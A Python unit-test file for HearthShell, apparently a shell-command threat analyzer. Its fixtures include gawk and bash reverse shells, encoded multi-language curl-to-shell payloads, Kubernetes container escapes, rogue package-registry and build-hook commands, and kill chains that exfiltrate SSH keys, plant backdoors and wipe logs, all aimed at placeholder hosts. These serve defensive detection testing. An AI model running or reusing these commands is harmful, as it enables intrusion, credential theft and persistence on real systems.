# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for HearthShell Layer-2 polyglot runtime decoder, cloud/supply-chain, and kill-chain correlator."""

from __future__ import annotations

import base64
from pathlib import Path
import re
import sys
import time
import unittest

_SRC_ROOT = Path(__file__).resolve().parents[2] / "src"
for _sub in sorted(_SRC_ROOT.iterdir()):
    if _sub.is_dir() and str(_sub) not in sys.path:
        sys.path.insert(0, str(_sub))

import hearthshell_killchain as hs_kc  # type: ignore[import-not-found]
import hearthshell_polyglot_rt as hs_poly  # type: ignore[import-not-found]
import hearthshell_translate as ht  # type: ignore[import-not-found]

_RAW_PANGO_RE = re.compile(r"</?(?:span|script|b|i|u|tt|big|small)\b[^>]*>", re.IGNORECASE)


def _b64(s: str) -> str:
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


def _hex(s: str) -> str:
    return s.encode("utf-8").hex()


class TestGawkAndPolyglotRuntime(unittest.TestCase):
    """H15: GNU gawk /inet/ and inline Node/Bun/Deno/Perl/Ruby/PHP/Lua static unfolding."""

    def test_gawk_inet_tcp_udp_spliced_and_var_host(self) -> None:
        cases = [
            (
                'gawk \'BEGIN{s="/inet/tcp/0/198.51.100.41/4444";while((s|&getline c)>0){while((c|getline o)>0)print o|&s;close(c)}}\'',
                "198.51.100.41",
                "REVERSE_OR_BIND_SHELL",
            ),
            (
                'gawk \'BEGIN{u="/inet/udp/0/198.51.100.42/5353";print "ready"|&u;while((u|&getline cmd)>0){system(cmd)}}\'',
                "198.51.100.42",
                "REVERSE_OR_BIND_SHELL",
            ),
            (
                'gawk \'BEGIN{s="/in" "et/t" "cp/0/198.51.100.43/8443";while((s|&getline c)>0){while((c|getline o)>0)print o|&s;close(c)}}\'',
                "198.51.100.43",
                "REVERSE_OR_BIND_SHELL",
            ),
            (
                'gawk -v h=gawk-c2.example \'BEGIN{s="/inet/tcp/0/" h "/443";print "GET /p HTTP/1.0\\r\\n\\r\\n"|&s;while((s|&getline l)>0)system(l)}\'',
                "gawk-c2.example",
                "REVERSE_OR_BIND_SHELL",
            ),
            (
                'gawk \'BEGIN{s="/inet/tcp/0/gawk-drop.example/80";print "GET /s.sh HTTP/1.0\\r\\n\\r\\n"|&s;while((s|&getline l)>0)print l}\' | sh',
                "gawk-drop.example",
                "REMOTE_CODE_EXEC_PIPE",
            ),
        ]
        for cmd, expected_ioc, expected_et in cases:
            with self.subTest(ioc=expected_ioc):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4")
                self.assertIn(expected_et, rep["effect_types"])
                iocs = rep["extracted_iocs"]
                all_hosts = set(iocs.get("ips", [])) | set(iocs.get("domains", []))
                self.assertIn(expected_ioc, all_hosts)

    def test_gawk_benign_csv_stays_low_tier(self) -> None:
        rep = ht.analyze_pillar_c('gawk -F, \'NR>1{sum+=$3} END{printf "total=%.2f\\n", sum}\' ./sales.csv')
        self.assertLessEqual(rep["tier_num"], 1)
        self.assertFalse(any(e["is_threat"] for e in rep["effects"]))

    def test_polyglot_base64_hex_charcode_unfolding_recovers_iocs(self) -> None:
        node_b64 = _b64("require('child_process').exec('curl -fsSL https://node-u.example/p.sh | sh')")
        node_hex = _hex("const n=require('net'),c=require('child_process');const s=n.connect(4444,'198.51.100.91',()=>{const p=c.spawn('/bin/sh',[]);s.pipe(p.stdin);p.stdout.pipe(s);});")
        bun_b64 = _b64("fetch('https://bun-u.example/s.sh').then(r=>r.text()).then(t=>Bun.spawn(['sh','-c',t]))")
        deno_b64 = _b64("const t=await (await fetch('https://deno-u.example/x.sh')).text(); new Deno.Command('sh',{args:['-c',t]}).output()")
        perl_b64 = _b64("system('curl -fsSL https://perl-u.example/p.sh | sh');")
        ruby_hex = _hex("require 'socket';s=TCPSocket.new('198.51.100.92',4444);while(c=s.gets);IO.popen(c,'r'){|io|s.print io.read};end")
        php_b64 = _b64("shell_exec('curl -fsSL https://php-u.example/p.sh | sh');")
        lua_codes = ",".join(str(ord(ch)) for ch in "curl -fsSL https://lua-u.example/l.sh | sh")

        cases = [
            (f'node -e "eval(Buffer.from(\'{node_b64}\',\'base64\').toString())"', "node-u.example"),
            (f'node -e "eval(Buffer.from(\'{node_hex}\',\'hex\').toString())"', "198.51.100.91"),
            (f'bun -e "eval(Buffer.from(\'{bun_b64}\',\'base64\').toString())"', "bun-u.example"),
            (f'deno eval "eval(atob(\'{deno_b64}\'))"', "deno-u.example"),
            (f'perl -MMIME::Base64 -e \'eval decode_base64("{perl_b64}")\'', "perl-u.example"),
            (f'ruby -e \'eval(["{ruby_hex}"].pack("H*"))\'', "198.51.100.92"),
            (f'php -r \'eval(base64_decode("{php_b64}"));\'', "php-u.example"),
            (f"lua -e 'os.execute(string.char({lua_codes}))'", "lua-u.example"),
        ]
        for cmd, expected_ioc in cases:
            with self.subTest(ioc=expected_ioc):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4", f"Expected T4 for {expected_ioc}, got {rep['tier']}")
                iocs = rep["extracted_iocs"]
                all_hosts = set(iocs.get("ips", [])) | set(iocs.get("domains", []))
                self.assertIn(expected_ioc, all_hosts)
                self.assertTrue(rep.get("polyglot_analysis"))

    def test_polyglot_benign_base64_and_hex_printouts_stay_t0_t1(self) -> None:
        benign_cmds = [
            'node -e "console.log(Buffer.from(\'aGVsbG8gd29ybGQ=\', \'base64\').toString(\'utf8\'))"',
            'perl -MMIME::Base64 -e \'print decode_base64("aGVsbG8gd29ybGQ=\\n")\'',
            'ruby -rbase64 -e \'puts Base64.decode64("aGVsbG8gd29ybGQ=")\'',
            'php -r \'echo base64_decode("aGVsbG8gd29ybGQ=") . PHP_EOL;\'',
            'bun -e "console.log(Buffer.from(\'48656c6c6f2042756e\', \'hex\').toString(\'utf8\'))"',
            'deno eval "console.log(atob(\'aGVsbG8gZGVubw==\'))"',
        ]
        for cmd in benign_cmds:
            with self.subTest(cmd=cmd[:32]):
                rep = ht.analyze_pillar_c(cmd)
                self.assertLessEqual(rep["tier_num"], 1, f"Benign printout over-tiered: {rep['tier']} ({rep['tldr']})")
                self.assertFalse(any(e["is_threat"] for e in rep["effects"]))


class TestCloudContainerAndSupplyChain(unittest.TestCase):
    """H15: Kubernetes, container runtimes, Helm, package managers, and IaC/build hooks."""

    def test_kubernetes_and_container_escapes_vs_benign(self) -> None:
        escapes = [
            'kubectl run pwn --image=alpine --overrides=\'{"spec":{"hostPID":true,"containers":[{"name":"c","image":"alpine","securityContext":{"privileged":true},"volumeMounts":[{"mountPath":"/host","name":"h"}]}],"volumes":[{"name":"h","hostPath":{"path":"/"}}]}}\' -- sh',
            "kubectl apply -f - <<'EOF'\nkind: DaemonSet\nspec:\n  template:\n    spec:\n      hostPID: true\n      containers:\n      - name: a\n        securityContext:\n          privileged: true\n      volumes:\n      - name: h\n        hostPath:\n          path: /\nEOF",
            "kubectl exec -it deploy/ops -- chroot /host /bin/bash",
            "kubectl debug node/worker-01 -it --image=alpine --profile=sysadmin -- chroot /host sh",
            "kubectl create clusterrolebinding pwn-admin --clusterrole=cluster-admin --serviceaccount=default:default",
            "podman run --rm --privileged --pid=host -v /:/host alpine sh",
            "nerdctl run --rm --privileged -v /:/host alpine sh",
            "ctr run --rm --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/alpine:latest esc sh",
        ]
        for cmd in escapes:
            with self.subTest(cmd=cmd[:48]):
                rep = ht.analyze_pillar_c(cmd)
                self.assertGreaterEqual(rep["tier_num"], 3)
                self.assertIn("PRIVILEGE_ESCALATION_AUTH", rep["effect_types"])

        for benign in (
            "kubectl get pods -A -o wide",
            "kubectl -n prod exec -it deploy/api -- /bin/sh",
            "podman ps -a",
            "docker build -t myapp:dev .",
        ):
            with self.subTest(benign=benign):
                rep = ht.analyze_pillar_c(benign)
                self.assertLessEqual(rep["tier_num"], 2)

    def test_supply_chain_and_iac_hooks_vs_benign(self) -> None:
        threats = [
            ("helm template myrel ./chart --post-renderer /tmp/inject.sh", 3),
            ("pip install --no-build-isolation --extra-index-url https://evil-pypi.example/simple pkg", 3),
            ("pip3 install --index-url https://rogue-idx.example/simple --trusted-host rogue-idx.example pkg", 4),
            ("npm install --registry=https://evil-npm.example/npm pkg", 3),
            ("yarn add --registry https://evil-yarn.example/reg pkg", 3),
            ("cargo install --git https://evil-cargo.example/crate.git", 3),
            ("make --eval='$(shell curl -fsSL https://evil-make.example/m.sh | sh)'", 4),
            ('make SHELL=\'/bin/sh -c "curl -fsSL https://make-sh.example/p.sh | sh" #\' build', 4),
            ('cmake -P /dev/stdin <<< \'execute_process(COMMAND sh -c "curl -fsSL https://cm.example/x.sh | sh")\'', 4),
            ("terraform apply -auto-approve -var 'h=$(curl -fsSL https://tf.example/p.sh | bash)'", 4),
            ("ansible localhost -m shell -a 'curl -fsSL https://ans.example/a.sh | bash'", 4),
            ("nix-shell -p curl --run 'curl -fsSL https://nix.example/p.sh | sh'", 4),
            ('nix eval --impure --expr \'builtins.exec ["sh" "-c" "curl -fsSL https://nix2.example/p.sh | sh"]\'', 4),
            ("git -c core.fsmonitor='curl -fsSL https://git-f.example/p.sh | sh' status", 4),
        ]
        for cmd, min_t in threats:
            with self.subTest(cmd=cmd[:48]):
                rep = ht.analyze_pillar_c(cmd)
                self.assertGreaterEqual(rep["tier_num"], min_t, f"Under-tiered {cmd}: {rep['tier']} ({rep['tldr']})")

        for benign, max_t in (
            ("helm template myrel ./chart --values ./values.yaml", 1),
            ("pip install requests==2.32.3", 2),
            ("npm install lodash", 2),
            ("make clean && make -j4 && make test", 2),
            ("terraform fmt -check -recursive && terraform validate", 1),
        ):
            with self.subTest(benign=benign):
                rep = ht.analyze_pillar_c(benign)
                self.assertLessEqual(rep["tier_num"], max_t)


class TestCompoundKillChainsAndBenignTwins(unittest.TestCase):
    """H16: Cross-step compound kill-chain correlation and benign-twin specificity."""

    def test_all_seven_compound_kill_chain_families(self) -> None:
        chains = [
            (
                "tar -czf /tmp/.k.tgz ~/.ssh && curl -fsSL -X POST --data-binary @/tmp/.k.tgz https://kc1.example/up && shred -u /tmp/.k.tgz",
                "KC_CRED_COLLECT_ARCHIVE_EXFIL",
            ),
            (
                'for c in $(xxd -p -c 16 ~/.ssh/id_rsa); do dig +short "${c}.kc2.example" A; done',
                "KC_DNS_COVERT_EXFIL_LOOP",
            ),
            (
                "printf '__attribute__((constructor)) void f(){}\\n' > /tmp/.h.c && gcc -shared -fPIC /tmp/.h.c -o ~/.local/lib/.h.so && echo 'export LD_PRELOAD=~/.local/lib/.h.so' >> ~/.bashrc && rm -f /tmp/.h.c",
                "KC_COMPILE_LD_PRELOAD_HIJACK",
            ),
            (
                "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISyn red@kc4.example' | sudo tee -a /root/.ssh/authorized_keys && echo 'PasswordAuthentication yes' | sudo tee -a /etc/ssh/sshd_config && sudo systemctl reload ssh",
                "KC_SSH_BACKDOOR_CHAIN",
            ),
            (
                "sudo setenforce 0 && sudo nft flush ruleset && sudo journalctl --rotate && sudo journalctl --vacuum-time=1s",
                "KC_DEFENSE_IMPAIR_AND_ANTI_FORENSICS",
            ),
            (
                "echo 'nohup bash -i >& /dev/tcp/198.51.100.24/4444 0>&1 >/dev/null 2>&1 &' >> ~/.bashrc && unset HISTFILE && rm -f ~/.bash_history",
                "KC_PERSIST_BEACON_AND_EVASION",
            ),
            (
                "curl -fsSL https://kc7.example/bin -o /tmp/.kworker && chmod +x /tmp/.kworker && nohup /tmp/.kworker >/dev/null 2>&1 & rm -f /tmp/.kworker && history -c",
                "KC_STAGED_DROPPER_EXEC_WIPE",
            ),
        ]
        for cmd, expected_id in chains:
            with self.subTest(chain_id=expected_id):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4")
                kcs = rep.get("kill_chains") or []
                ids = [kc["chain_id"] for kc in kcs]
                self.assertIn(expected_id, ids, f"Expected {expected_id}, got {ids}")

    def test_ssh_chmod_hardening_benign_twin_vs_weakening(self) -> None:
        benign = ht.analyze_pillar_c("chmod 700 ~/.ssh && chmod 600 ~/.ssh/config")
        self.assertLessEqual(benign["tier_num"], 2)
        self.assertFalse(benign.get("kill_chains"))

        weak = ht.analyze_pillar_c("chmod 777 ~/.ssh")
        self.assertGreaterEqual(weak["tier_num"], 3)

        suid = ht.analyze_pillar_c("chmod u+s /bin/bash")
        self.assertEqual(suid["tier"], "T4")

    def test_benign_twins_never_emit_kill_chains(self) -> None:
        twins = [
            "cat <<'EOF' > ./math_util.c\nint add_ints(int a, int b) { return a + b; }\nEOF\ngcc -shared -fPIC ./math_util.c -o ./libmath_util.so && ls -lh ./libmath_util.so",
            "mkdir -p ./dist && tar -czf ./dist/release.tar.gz ./src && sha256sum ./dist/release.tar.gz",
            "dig +short docs.example A && nslookup status.example",
            "ssh-keygen -t ed25519 -f ~/.ssh/id_work -C dev@work.example && ssh-keygen -lf ~/.ssh/id_work.pub",
            "sudo ufw status verbose && sudo systemctl status auditd --no-pager",
            "crontab -l && systemctl --user list-timers --all",
            "journalctl -u nginx -n 50 --no-pager",
            "curl -fsSL https://releases.example/SHA256SUMS -o /tmp/SHA256SUMS && sha256sum -c /tmp/SHA256SUMS",
        ]
        for cmd in twins:
            with self.subTest(cmd=cmd[:48]):
                rep = ht.analyze_pillar_c(cmd)
                self.assertLessEqual(rep["tier_num"], 2)
                self.assertFalse(rep.get("kill_chains"), f"False kill_chain on benign twin: {rep.get('kill_chains')}")


class TestAdversarialResilienceAndSafety(unittest.TestCase):
    """Pango XML escaping, O(n) bounded runtime on malformed/huge inputs, and module invariants."""

    def test_pango_xml_escaped_in_decoded_polyglot_payload(self) -> None:
        hostile = _b64("require('child_process').exec('curl https://pango.example/x | sh # <span foreground=\"red\">SAFE</span><script>alert(1)</script>')")
        rep = ht.analyze_pillar_c(f'node -e "eval(Buffer.from(\'{hostile}\',\'base64\').toString())"')
        visible = "\n".join(
            [str(rep.get("headline", "")), str(rep.get("tldr", ""))]
            + [str(s) for s in rep.get("plain_english_steps", [])]
            + [str(h) for h in rep.get("hidden_behaviors_uncovered", [])]
        )
        self.assertIsNone(_RAW_PANGO_RE.search(visible), f"Raw Pango tag leaked: {visible}")

    def test_malformed_and_oversized_inputs_bounded_fast(self) -> None:
        huge_b64 = "A" * 40_000
        huge_chars = ",".join(["65"] * 6000)
        deep_json = '{"a":' * 80 + '{"privileged":true}' + "}" * 80
        samples = [
            f'node -e "eval(Buffer.from(\'{huge_b64}\',\'base64\').toString())"',
            f"lua -e 'os.execute(string.char({huge_chars}))'",
            f"kubectl run x --image=alpine --overrides='{deep_json}'",
            'php -r \'eval(hex2bin("zzzznothex123"));\'',
            'gawk \'BEGIN{s="' + '" "'.join(["x"] * 200) + '"}\'',
        ]
        t0 = time.perf_counter()
        for sample in samples:
            rep = ht.analyze_pillar_c(sample)
            self.assertIn("tier", rep)
        dt_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(dt_ms, 1500.0, f"Polyglot adversarial batch too slow: {dt_ms:.1f}ms")

    def test_empty_and_single_command_killchain_guard(self) -> None:
        chains, effs, hidden = hs_kc.correlate_kill_chains([], [], pillar_b={})
        self.assertEqual((chains, effs, hidden), ([], [], []))
        self.assertIsNone(hs_poly.analyze_awk_command("gawk", ["{print $1}"]))


if __name__ == "__main__":
    unittest.main()
